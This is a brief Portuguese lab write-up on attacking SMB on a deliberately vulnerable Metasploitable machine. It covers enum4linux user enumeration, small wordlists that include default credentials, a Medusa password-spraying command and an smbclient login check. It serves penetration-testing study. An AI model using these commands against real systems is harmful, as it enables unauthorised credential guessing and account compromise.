# SMB – Enumeração de usuários e Password Spraying

## Simulando um cenário corporativo mal configurado
## Enumeração de usuários com Enum4linux

**Objetivo:** Identificar usuários e informações disponibilizadas pelo serviço SMB da máquina vulnerável.
```bash
enum4linux -a ip_metasploitable | tee enum4_output.txt
```

**Explicação dos parâmetros:**
- `enum4linux`: ferramenta utilizada para enumeração de informações relacionadas ao SMB.
- `-a`: solicita um conjunto abrangente de verificações de enumeração.
- `tee enum4_output.txt`: exibe o resultado no terminal e também salva as informações no arquivo indicado.

Para consultar posteriormente as informações registradas, foi utilizado:
```bash
less enum4_output.txt
```
## Criação das Wordlists
**Objetivo:** Criar listas simples de usuários e senhas para utilização nos testes do ambiente controlado.
Foram preparados dois arquivos:
- `smb_users.txt`: lista de usuários de teste.
- `senhas_spray.txt`: lista de senhas de teste.

```bash
echo -e 'user\nmsfadmin\nservice' > smb_users.txt

echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```
## Password Spraying com Medusa
Durante a atividade, foi estudada a utilização do módulo SMBNT para simular tentativas de autenticação no serviço SMB.
```bash
medusa -h ip_metasploitable -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
**Parâmetros estudados:**

- `-h`: identifica o endereço do host de destino.
- `-U`: indica a lista de usuários.
- `-P`: indica a lista de senhas.
- `-M smbnt`: identifica o módulo relacionado à autenticação SMB/NTLM.
- `-t`: configura a quantidade de tarefas simultâneas.
- `-T`: configura a quantidade de hosts processados em paralelo.

## Validação do acesso com SMBClient
Testando o Acesso Utilizando o smbclient. Provando que o acesso conseguindo é real
```bash
smbcliente -L //ip_metasploitable -U msfadmin
```
